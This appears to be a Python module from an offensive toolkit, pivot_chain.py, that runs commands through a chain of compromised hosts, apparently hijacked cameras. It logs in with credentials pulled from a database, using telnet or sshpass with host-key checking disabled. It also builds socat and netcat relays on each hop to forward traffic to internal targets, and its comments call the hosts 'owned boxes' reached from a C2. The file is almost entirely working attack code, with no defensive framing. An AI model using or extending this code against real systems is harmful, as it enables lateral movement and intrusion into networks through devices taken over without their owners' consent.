"""
pivot_chain.py — Multi-hop pivoting through compromised hosts.

Uses telnet_client (or SSH via paramiko) to chain command execution
through a series of owned boxes: C2 -> hop1 -> hop2 -> target.

Also provides port-forwarding via chained netcat/socat relays.

Public API:
    chain_exec(hops, command, ...) -> str
    setup_relay(hops, target_ip, target_port, local_port, ...) -> dict
    tear_down_relay(ip, relay_port, ...) -> bool
    get_active_relays() -> list[dict]
"""
from __future__ import annotations

import threading
import time
from datetime import datetime

from telnet_client import execute_command as _t_exec
from database import get_camera, log_scan

try:
    import paramiko
    HAS_PARAMIKO = True
except Exception:
    HAS_PARAMIKO = False


def _exec(ip, cmd, user, pwd, port, prefer='telnet', timeout=15):
    if prefer == 'ssh' and HAS_PARAMIKO:
        try:
            cli = paramiko.SSHClient()
            cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            cli.connect(ip, port=port if port != 23 else 22,
                        username=user, password=pwd, timeout=timeout,
                        allow_agent=False, look_for_keys=False)
            _, stdout, stderr = cli.exec_command(cmd, timeout=timeout)
            out = stdout.read().decode(errors='replace') + \
                  stderr.read().decode(errors='replace')
            cli.close()
            return out
        except Exception as e:
            return f'ERROR(ssh): {e}'
    return _t_exec(ip, cmd, user, pwd, port)


def _creds(ip):
    """Pull creds from DB for a known camera/host."""
    cam = get_camera(ip)
    if not cam:
        return 'root', '', 23
    user = cam.get('username', 'root')
    pwd = cam.get('password', '')
    try:
        port = int(cam.get('shell_type', '23') or 23)
    except Exception:
        port = 23
    return user, pwd, port


# =====================================================================
#  Chain execution: C2 -> hop1 -> hop2 -> ... -> final cmd
# =====================================================================
def chain_exec(hops: list[str], command: str, prefer='telnet',
               timeout=20) -> str:
    """
    Execute `command` through a chain of compromised hosts.
    hops: list of IPs (each must be in DB with creds).
    The command runs on the LAST hop.
    
    Strategy: nest the command inside ssh/telnet calls on each hop.
    For short chains (<=3) we use direct relay; for longer ones
    we build a socat/nc pipeline.
    """
    if not hops:
        return 'ERROR: empty hop list'

    if len(hops) == 1:
        u, p, port = _creds(hops[0])
        result = _exec(hops[0], command, u, p, port, prefer=prefer, timeout=timeout)
        log_scan('pivot_chain', hops[0], 'exec', result[:200], 1)
        return result

    # For multi-hop: execute on hop[0], telling it to ssh/telnet into hop[1], etc.
    # Build nested command from inside out
    inner = command
    for hop_ip in reversed(hops[1:]):
        hu, hp, hport = _creds(hop_ip)
        # Try sshpass first, fall back to telnet wrapper
        safe_cmd = inner.replace("'", "'\\''")
        if prefer == 'ssh':
            inner = (f"sshpass -p '{hp}' ssh -o StrictHostKeyChecking=no "
                     f"-p {hport if hport != 23 else 22} {hu}@{hop_ip} "
                     f"'{safe_cmd}' 2>/dev/null")
        else:
            # Use expect-like heredoc for telnet chaining
            inner = (f"(echo '{hu}'; sleep 0.5; echo '{hp}'; sleep 0.5; "
                     f"echo '{safe_cmd}'; sleep 1; echo 'exit') | "
                     f"telnet {hop_ip} {hport} 2>/dev/null")

    # Execute the outermost command on hop[0]
    u, p, port = _creds(hops[0])
    result = _exec(hops[0], inner, u, p, port, prefer=prefer, timeout=timeout)
    log_scan('pivot_chain', '->'.join(hops), 'chain_exec', result[:200], 1)
    return result


# =====================================================================
#  Port-forwarding relay via nc/socat on intermediate hops
# =====================================================================
_active_relays: list[dict] = []
_relay_lock = threading.Lock()


def setup_relay(hops: list[str], target_ip: str, target_port: int,
                relay_port: int = 9999, prefer='telnet', timeout=15) -> dict:
    """
    Set up a port-forwarding relay: traffic to hop[0]:relay_port gets
    forwarded through the chain to target_ip:target_port.
    """
    if not hops:
        return {'ok': False, 'error': 'no hops'}

    hop_ip = hops[0]
    u, p, port = _creds(hop_ip)

    if len(hops) == 1:
        # Direct relay on hop[0]
        fwd_cmd = (f'(socat TCP-LISTEN:{relay_port},fork,reuseaddr '
                   f'TCP:{target_ip}:{target_port} &) 2>/dev/null || '
                   f'(mkfifo /tmp/rly_{relay_port} 2>/dev/null; '
                   f'(nc -lk -p {relay_port} < /tmp/rly_{relay_port} | '
                   f'nc {target_ip} {target_port} > /tmp/rly_{relay_port} &))')
    else:
        # Chain: set up relay on each hop
        next_port = relay_port + 1
        for i, next_hop in enumerate(hops[1:]):
            nu, np, nport = _creds(next_hop)
            fwd = (f'(socat TCP-LISTEN:{next_port + i},fork,reuseaddr '
                   f'TCP:{target_ip if i == len(hops)-2 else hops[i+2]}:'
                   f'{target_port if i == len(hops)-2 else next_port + i + 1} &) 2>/dev/null')
            _exec(next_hop, fwd, nu, np, nport, prefer=prefer, timeout=timeout)

        fwd_cmd = (f'(socat TCP-LISTEN:{relay_port},fork,reuseaddr '
                   f'TCP:{hops[1]}:{next_port} &) 2>/dev/null')

    out = _exec(hop_ip, fwd_cmd, u, p, port, prefer=prefer, timeout=timeout)
    verify = _exec(hop_ip, f'ss -tlnp 2>/dev/null | grep {relay_port} || '
                           f'netstat -tlnp 2>/dev/null | grep {relay_port}',
                   u, p, port, prefer=prefer, timeout=8)

    ok = str(relay_port) in (verify or '')
    relay_info = {
        'ok': ok, 'hop': hop_ip, 'relay_port': relay_port,
        'target': f'{target_ip}:{target_port}',
        'chain': hops, 'started': datetime.now().isoformat(),
        'evidence': (verify or out)[:300],
    }
    if ok:
        with _relay_lock:
            _active_relays.append(relay_info)
    log_scan('pivot_chain', hop_ip, 'relay',
             f':{relay_port}->{target_ip}:{target_port}', int(ok))
    return relay_info


def tear_down_relay(ip: str, relay_port: int, prefer='telnet') -> bool:
    u, p, port = _creds(ip)
    _exec(ip, f'pkill -f "LISTEN:{relay_port}" 2>/dev/null; '
              f'fuser -k {relay_port}/tcp 2>/dev/null',
          u, p, port, prefer=prefer, timeout=8)
    with _relay_lock:
        _active_relays[:] = [r for r in _active_relays
                             if not (r['hop'] == ip and r['relay_port'] == relay_port)]
    log_scan('pivot_chain', ip, 'relay_teardown', f'port={relay_port}', 1)
    return True


def get_active_relays() -> list[dict]:
    with _relay_lock:
        return list(_active_relays)


if __name__ == '__main__':
    import sys
    if len(sys.argv) < 3:
        print('usage: pivot_chain.py <hop1,hop2,...> <command>')
        sys.exit(1)
    hops = sys.argv[1].split(',')
    cmd = ' '.join(sys.argv[2:])
    print(chain_exec(hops, cmd))
